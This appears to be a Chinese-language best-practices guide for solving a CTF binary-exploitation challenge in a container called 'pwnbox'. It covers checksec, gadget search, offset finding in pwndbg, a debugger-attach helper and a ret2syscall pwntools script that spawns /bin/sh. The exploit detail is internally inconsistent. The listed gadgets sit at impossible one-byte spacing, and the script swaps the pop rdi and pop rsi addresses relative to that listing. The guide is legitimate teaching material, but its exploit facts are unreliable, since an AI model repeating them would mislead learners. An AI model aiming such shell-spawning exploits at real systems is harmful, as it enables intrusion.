# 最佳实践：从拿到题目到打通

这份文档走一遍完整的做题流程，每一段都可以直接在 pwnbox 里复现。
假设题目已经放进 `/root/workspace`。

---

## 1. 先看保护

```bash
pwn checksec ./pwn2
```

```
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

`checksec` 和 `pwn checksec` 等价，选顺手的那个。`pwn checksec` 的优势是
后面接 pwntools 脚本时不需要再装一遍。

容器里没有 `file` 命令（为了控制镜像体积），要看架构用：

```bash
readelf -h ./pwn2 | grep -E "Class|Machine"
```

---

## 2. 看反汇编

```bash
objdump -d -M intel ./pwn2 | sed -n '/<main>:/,/^$/p'
```

或者直接进 pwndbg：

```bash
gdb -q ./pwn2
pwndbg> disassemble main
```

---

## 3. 找 gadget

```bash
ROPgadget --binary ./pwn2 --only "pop|ret"
```

```
0x0000000000401655 : pop rdi ; ret
0x0000000000401656 : pop rsi ; ret
0x0000000000401657 : pop rdx ; ret
0x0000000000401658 : pop rax ; ret
0x0000000000401659 : syscall ; ret
```

偏门一点用 `ropper`：

```bash
ropper --file ./pwn2 --search "pop rdi"
```

**小技巧**：手工埋的 gadget farm 通常不对齐，`ROPgadget` 默认只报对齐地址。
加 `--multibr` 或直接在 pwndbg 里 `search` 字节序列（`5f c3`）更可靠：

```
pwndbg> search -t byte 0x5f, 0xc3
```

---

## 4. 在 pwndbg 里确认溢出偏移

最稳的办法是让程序跑起来、在 `read` 之后下断点，然后灌一个带标记的
cyclical 串，看 `rsp` 上落的是哪一段。

```python
from pwn import *
context.log_level = 'debug'
p = process('./pwn2')
p.sendline(cyclic(200))
# 崩溃后在 pwndbg 里：
#   pwndbg> cyclic -l 0x6161616b
#   -> 72
```

`-l` 参数直接给出偏移量，不用自己数。

---

## 5. pwndbg 联动调试（pwnbox 特有）

传统做法是 `gdb.attach()` 弹一个新的终端窗口，在 Windows 上要么弹不出来，
要么弹出来挡住脚本输出。pwnbox 把这个过程改成了**同屏分屏**：gdb 开在
页签右侧，左边继续看脚本输出。

```python
from pwn import *
import pwnbox_dbg

p = process('./pwn2')
# 默认会等 gdb 真的把进程停住（状态变 T）才返回，所以下一行就能安全发 payload
pwnbox_dbg.attach_proc(p, gdbscript='b *0x401699\nc')
p.sendline(payload)
```

`attach_proc` 的工作方式：往 `/root/workspace/.pwnbox/` 写一个请求文件，
前端每 2 秒轮询一次，发现请求就为当前页签开分屏，在新栏里执行
`gdb -p <pid>`。

**为什么必须等**：gdb 要 2~4 秒才到，如果脚本抢在这之前 `sendline`，
进程可能已经按坏输入崩了，表现为 `ptrace: Operation not permitted`。
所以 `attach_proc()` 默认 `wait=True`：它轮询 `/proc/<pid>/stat`，
直到状态变成 `T`（ptrace 停住）才返回；想完全手动控制就传 `wait=False`，
之后自己调 `pwnbox_dbg.wait_attached(p.pid)`。

关掉联动、回到普通 `gdb.attach()` 的做法：

```bash
export PWNBOX_NO_TMUX_ATTACH=1
```

---

## 6. 写利用脚本

右侧编辑器打开 `exploit.py`，`Ctrl+Enter` 直接在容器里跑，输出落在终端。

一个 ret2syscall 的最小骨架：

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

elf = ELF('./pwn2', checksec=False)
io = process('./pwn2')

pop_rdi = 0x401656
pop_rsi = 0x401655
pop_rdx = 0x401657
pop_rax = 0x401658
syscall = 0x401659
bss     = 0x4a9000

payload  = b'A' * 72
payload += p64(pop_rdi) + p64(0) + p64(pop_rsi) + p64(bss) + p64(pop_rdx) + p64(0x100) + p64(elf.plt['read'])
payload += p64(pop_rax) + p64(59) + p64(pop_rdi) + p64(bss) + p64(pop_rsi) + p64(0) + p64(pop_rdx) + p64(0) + p64(syscall)

io.send(payload)
io.send(b'/bin/sh\x00')
io.interactive()
```

**栈对齐**：`system` / `execve` 走 libc 时会遇到 `movaps` 段错误，那是
`rsp % 16 != 8` 造成的。在调用前多垫一个 `ret`（`p64(ret_gadget)`）就能解决。
这是新手最常见的卡点，见到 `SIGSEGV in do_system` 先查对齐。

---

## 7. 常见坑

**`python3` 里 import pwn 失败**
`PATH` 没指到 venv。容器默认已经指好了（`/opt/pwn-venv/bin` 在最前），
如果手动改过环境变量，用 `which python3` 确认指向 `/opt/pwn-venv/bin/python3`。

**gdb 不加载 pwndbg**
多半是 `HOME` 丢了。手动补：

```bash
HOME=/root gdb -q ./pwn2
```

**`-m32` 编译报错**
镜像已装 multilib，报错通常是漏了 `-m32` 的头文件：

```bash
gcc -m32 -o p32 test.c    # 需要 gcc-multilib，已装
```

**上传大文件失败**
RAW 接口单次上传有体积上限（约 180KB）。大文件先压缩分块：

```bash
split -b 48k pwn2.gz pwn2.gz.part.
cat pwn2.gz.part.* | gunzip > pwn2
```

**终端里回车打到了 gdb 面板**
分屏后焦点可能在右侧。点一下左边终端再敲，或者用页签右键菜单关闭调试栏。

---

## 8. 环境自检清单

换机器或重建容器后，用这一段确认工具链是好的：

```bash
python3 -c "import pwn; print('pwntools', pwn.__version__)"
gdb -q -batch -ex "pi print('pwndbg ok')" 2>&1 | tail -1
checksec --version | head -1
ROPgadget --version | head -1
echo 'int main(){return 0;}' > /tmp/t.c && gcc -m32 /tmp/t.c -o /tmp/t32 && echo "m32 ok"
```

五项全过，环境就是完整的。
